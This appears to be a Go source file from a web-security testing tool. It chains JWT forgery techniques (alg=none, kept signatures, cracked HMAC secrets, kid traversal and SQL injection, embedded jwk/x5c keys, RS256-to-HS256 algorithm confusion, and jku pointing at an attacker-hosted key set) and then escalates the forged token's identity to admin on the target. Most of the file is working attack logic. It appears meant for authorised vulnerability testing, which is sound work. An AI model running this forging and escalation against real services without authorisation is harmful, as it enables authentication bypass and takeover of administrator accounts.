package jwtscan

// One generic entry point that ties the forging primitives (forge.go),
// the acceptance oracle (jwtscan.go), and the identity-escalation driver
// (escalate.go) together: build every candidate Signer this package
// knows, find the first the target actually accepts, and -- if it does --
// escalate its identity to admin. Both the scanner and offline harnesses
// drive the suite through this function, so there is exactly one place
// that decides "accepted" and "escalated."

import (
	"context"
	"crypto/rsa"
	"strings"
)

// Publisher hosts attacker-controlled content at a fresh URL the target
// can fetch (bbtool's native OOB listener implements it). Supplied only
// when jku-header hosting should be attempted; nil disables it.
type Publisher interface {
	Publish(body []byte, contentType, ext string) (url string, cleanup func(), err error)
}

// candidateSigners returns every Signer worth trying against t, cheapest/
// most-likely first. jku hosting is included only when pub != nil.
func candidateSigners(ctx context.Context, t Token, baseURL string, pub Publisher) ([]Signer, []func()) {
	header, _, _, _, ok := Decode(t.Raw)
	if !ok {
		return nil, nil
	}
	alg, _ := header["alg"].(string)
	var signers []Signer
	var cleanups []func()

	// Signature-not-verified and alg=none are always worth a shot.
	signers = append(signers, KeepSigSigner(t.Raw), NoneSigner())

	// Cracked/weak HMAC secret (offline).
	if secret, _, cracked := CrackWeakSecret(t); cracked {
		signers = append(signers, HMACSigner(secret, nil))
	}

	// kid traversal + kid SQLi (only meaningful if the token carries kid,
	// but harmless to try regardless -- a server ignoring kid just rejects).
	for _, kid := range kidTraversalPayloads {
		signers = append(signers, KidTraversalSigner(kid))
	}
	for _, tpl := range kidSQLiTemplates {
		key := "bbtoolk" + randHex(8)
		signers = append(signers, KidSQLiSigner(sprintfTpl(tpl, key), key))
	}

	// Embedded jwk / x5c.
	kid := "bbtool-" + randHex(6)
	if s, err := EmbeddedJWKSigner(kid); err == nil {
		signers = append(signers, s)
	}
	if s, err := EmbeddedX5CSigner(kid); err == nil {
		signers = append(signers, s)
	}

	// RS256->HS256 algorithm confusion: fetch the target's public keys and
	// use each PEM form as the HMAC secret.
	if isAsymmetricAlg(alg) {
		for _, k := range fetchJWKSKeys(ctx, baseURL) {
			for _, pem := range pemSecretsForKey(k) {
				signers = append(signers, AlgConfusionSigner(pem))
			}
		}
	}

	// jku header hosting (needs a publisher).
	if pub != nil {
		if key, err := GenerateRSAKey(); err == nil {
			doc := JWKSDocument(&key.PublicKey, kid)
			if u, cleanup, err := pub.Publish(doc, "application/json", "/jwks.json"); err == nil {
				cleanups = append(cleanups, cleanup)
				signers = append(signers, JKUSigner(u, kid, key))
			}
		}
	}

	return signers, cleanups
}

// confirmAccepted reports whether forging t's OWN claims with signer yields
// a token authedURL treats exactly like the real token (and unlike no
// credentials), reproduced twice -- the package's standard acceptance bar.
func confirmAccepted(ctx context.Context, authedURL string, t Token, signer Signer) (bool, string) {
	header, claims, _, _, ok := Decode(t.Raw)
	if !ok {
		return false, ""
	}
	carrier := CarrierFor(t)
	bl, err := captureBaseline(ctx, authedURL, carrier, t.Raw)
	if err != nil || (bl.realAuthStatus == bl.noAuthStatus && closeEnough(bl.realAuthLen, bl.noAuthLen)) {
		return false, ""
	}
	forged, err := signer.Sign(header, claims)
	if err != nil {
		return false, ""
	}
	yes, undecidable, _, _, raw, err := replayAndReproduce(ctx, authedURL, carrier, forged, bl, looksAuthenticated)
	if err != nil || undecidable || !yes {
		return false, ""
	}
	return true, raw
}

// RunEscalationSuite finds the first Signer the target accepts (confirmed
// on authedURL with the token's own claims) and escalates its identity to
// admin against adminPaths under baseURL. It returns one finding for the
// confirmed signature bypass, one for a confirmed escalation (if any), and
// the EscalationResult (carrying the forged admin token for an authorized
// follow-up action). adminPaths may be nil for the defaults.
//
// Only the FIRST accepted signer is escalated: once signatures can be
// forged, the specific technique no longer changes the impact, and
// escalating every variant would just repeat the same admin action.
func RunEscalationSuite(ctx context.Context, baseURL, authedURL string, t Token, adminPaths []string, pub Publisher) ([]Finding, EscalationResult) {
	signers, cleanups := candidateSigners(ctx, t, baseURL, pub)
	defer func() {
		for _, c := range cleanups {
			c()
		}
	}()

	var out []Finding
	for _, s := range signers {
		if ctx.Err() != nil {
			break
		}
		accepted, raw := confirmAccepted(ctx, authedURL, t, s)
		if !accepted {
			continue
		}
		out = append(out, Finding{
			Title:     "JWT signature forgeable via " + s.Name,
			Severity:  SeverityHigh,
			Exploited: true,
			Description: "A token from " + t.Source + " was forged using the " + s.Name + " technique and " + authedURL +
				" accepted it exactly as it accepts the real token (and unlike an unauthenticated request), reproduced on two requests. The signature can be forged, so any claim in the token is attacker-controlled.",
			Evidence: s.Name, URL: authedURL, RawRequest: raw,
		})
		res, f := EscalateIdentity(ctx, baseURL, t.Raw, t.Source, s, adminPaths, nil)
		if f.Title != "" {
			out = append(out, f)
		}
		return out, res
	}
	return out, EscalationResult{}
}

func sprintfTpl(tpl, key string) string {
	return strings.Replace(tpl, "%s", key, 1)
}

var _ = rsa.PublicKey{}
